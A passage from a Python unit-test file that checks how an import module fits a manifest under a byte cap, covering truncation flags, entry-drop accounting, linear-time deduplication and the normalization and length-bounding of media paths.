        # collection. (Two earlier tests pinned the wrong, lossy result
        # because their fixtures sat below the cap while the fit compared
        # against the reduced limit.)
        manifest, count = self._paths_below_the_cap(10)
        out = imports._fit_manifest(manifest)
        self.assertEqual(len(out["missing_media"]), count)
        self.assertGreaterEqual(count, 90_000)
        self.assertNotIn("truncated", out)
        self.assertEqual(len(out["refused"]), 25)
        self.assertEqual(len(out["links"]), 1)

    def test_fit_keeps_both_paths_below_the_cap(self):
        # The old test's fixture sat 10 bytes below the full cap and still
        # demanded two fewer paths; the correct result keeps both.
        base = self._fit_fixture(
            refused=[f"https://x.example/{i}" for i in range(25)],
            prompts={"0" * 64: {"interpreted": "p"}},
            links={"https://l.example/": {"interpreted": "l"}})
        base["missing_media"] = ["a", "b"]
        self._padded_to_over(base, -10)  # 10 bytes below the cap
        out = imports._fit_manifest(base)
        self.assertEqual(out["missing_media"], ["a", "b"])
        self.assertNotIn("truncated", out)

    def test_fit_adds_no_flag_when_the_manifest_fits(self):
        # The flag records dropped entries; a manifest 10 bytes below the
        # cap that fits keeps its only link and gains no flag. The old fit
        # compared against the reduced limit first, so a manifest inside
        # (cap - flag cost, cap) lost its only link.
        links = {"https://l.example/": {"interpreted": "l" * 250_000}}
        manifest = self._fit_fixture(links=links)
        self._padded_to_over(manifest, -10)  # 10 bytes below the cap
        self.assertLess(imports._byte_len(manifest),
                        imports.MANIFEST_MAX_BYTES)
        self.assertGreater(imports._byte_len(manifest),
                           imports.MANIFEST_MAX_BYTES
                           - imports._pop_cost(True, key="truncated"))
        out = imports._fit_manifest(manifest)
        self.assertEqual(len(out["links"]), 1)
        self.assertNotIn("truncated", out)

    def test_map_drop_stops_at_the_measured_need(self):
        # A map entry frees its key, its value and the ": " pair plus one
        # ", " when entries remain — four separator bytes, not two. The old
        # two-byte credit under-counted, so the loop popped a second 90 KB
        # entry after one pop already covered the excess.
        tiny = {"https://b.example/": "y" * 10}
        big = {"https://a.example/": "x" * 90_000}
        manifest = self._fit_fixture(seen={**tiny, **big})
        one_pop = (imports._byte_len({"": 0, "https://a.example/": "x" * 90_000})
                   - imports._byte_len({"": 0}))
        flag_cost = imports._pop_cost(True, key="truncated")
        self._padded_to_over(manifest, one_pop - 1 - flag_cost)
        out = imports._fit_manifest(manifest)
        self.assertEqual(len(out["seen"]), 1)
        self.assertIn("https://b.example/", out["seen"])
        self.assertLessEqual(imports._byte_len(out),
                             imports.MANIFEST_MAX_BYTES)
        self.assertTrue(out["truncated"])

    def test_missing_media_dedupe_stays_linear(self):
        # Deduplicating the missing list scanned every earlier path for
        # each new one: at the allowed 16,000 distinct paths that is about
        # 128 million comparisons before the fit even runs. Membership is
        # set-based now; the probe counts value comparisons through a
        # normpath stub.
        class CountingPath(str):
            hits = 0

            def __eq__(self, other):
                CountingPath.hits += 1
                return str.__eq__(self, other)

            def __hash__(self):
                return str.__hash__(self)

        paths = [f"cache/gone-{i}" for i in range(2500)]
        with mock.patch.object(os.path, "normpath",
                               lambda p: CountingPath(str(p))):
            result = imports._manifest(
                [], [], {}, [], {"files": {}, "missing": paths}, "test")
        self.assertLess(CountingPath.hits, 20_000)
        self.assertEqual(len(result["missing_media"]), 2500)
        self.assertNotIn("truncated", result)

    def test_truncation_flag_fits_inside_the_cap(self):
        # The flag costs about 20 stored bytes; fitting to the cap before
        # adding it let a result land up to 19 bytes over. The fit now
        # reserves the flag's measured cost, through the real _manifest.
        key = "https://s0.example/"
        filler_key = "https://f.example/"
        skeleton = imports._manifest([], [], {}, [],
                                     {"files": {}, "missing": []}, "test")
        s0 = imports._byte_len(skeleton)
        cost = (imports._byte_len({"": 0, key: "AA"})
                - imports._byte_len({"": 0}))
        n = (imports.MANIFEST_MAX_BYTES + 15 - s0 - 300) // cost
        rem = imports.MANIFEST_MAX_BYTES + 15 - s0 - n * cost
        filler_cost_probe = (imports._byte_len({"": 0, filler_key: ""})
                             - imports._byte_len({"": 0}))
        filler_len = rem - (filler_cost_probe - 2)
        seen = {filler_key: "F" * filler_len}
        seen.update({f"https://s{i}.example/": "AA" for i in range(n)})
        result = imports._manifest([], [], seen, [],
                                   {"files": {}, "missing": []}, "test")
        self.assertGreater(imports._byte_len(result),
                           imports.MANIFEST_MAX_BYTES - 100)
        self.assertLessEqual(imports._byte_len(result),
                             imports.MANIFEST_MAX_BYTES)
        self.assertTrue(result["truncated"])

    def test_media_keys_are_normalized_and_bounded(self):
        # Redundant ./ spellings stored verbatim, and a 600-char path
        # entered the stored copy whole. The stored key is the normalized
        # relative path; paths past the bound are omitted whole, never
        # merged, and the omission records truncated.
        files = {"./cache/abc": {"sha256": "0" * 64, "size": 1},
                 "x" * 600: {"sha256": "1" * 64, "size": 2},
                 "y" * 600: {"sha256": "2" * 64, "size": 3}}
        result = imports._manifest([], [], {}, [],
                                   {"files": files, "missing": []}, "test")
        self.assertIn("cache/abc", result["media_files"])
        self.assertEqual(len(result["media_files"]), 1)
        self.assertEqual(result["counts"]["media_files"], 3)
        self.assertTrue(result["truncated"])

    def test_missing_media_paths_are_bounded(self):
        # Without an import cache every unresolved path lands in the
        # missing list, so a 600-char path stored whole. Past the bound
        # the path is omitted and the omission records truncated.
        result = imports._manifest(
            [], [], {}, [],
            {"files": {}, "missing": ["cache/gone", "z" * 600]}, "test")
        self.assertEqual(result["missing_media"], ["cache/gone"])
        self.assertEqual(result["counts"]["missing_media"], 2)
        self.assertTrue(result["truncated"])
